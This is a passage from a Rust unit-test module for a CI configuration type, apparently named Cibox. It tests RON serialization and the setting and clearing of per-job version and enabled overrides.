        assert!(!ron_str.contains("enabled"), "{ron_str}");
        assert!(!ron_str.contains("rust_test"), "{ron_str}");
        assert_eq!(parse_config(&ron_str).unwrap(), config);
    }

    #[test]
    fn test_versions_override_round_trip() {
        let mut config = CiboxConfig::default();
        config.set_versions_override("node-test", Some(vec!["22".to_string()]));
        assert_eq!(
            config.versions_override("node-test"),
            Some(&vec!["22".to_string()])
        );
        config.set_versions_override("node-test", None);
        assert!(config.is_default());
    }

    #[test]
    fn test_enabled_override_round_trip() {
        let mut config = CiboxConfig::default();
        config.set_enabled_override("python-fmt", Some(true));
        assert_eq!(config.enabled_override("python-fmt"), Some(true));
        config.set_enabled_override("python-fmt", None);
        assert!(config.is_default());
    }
}
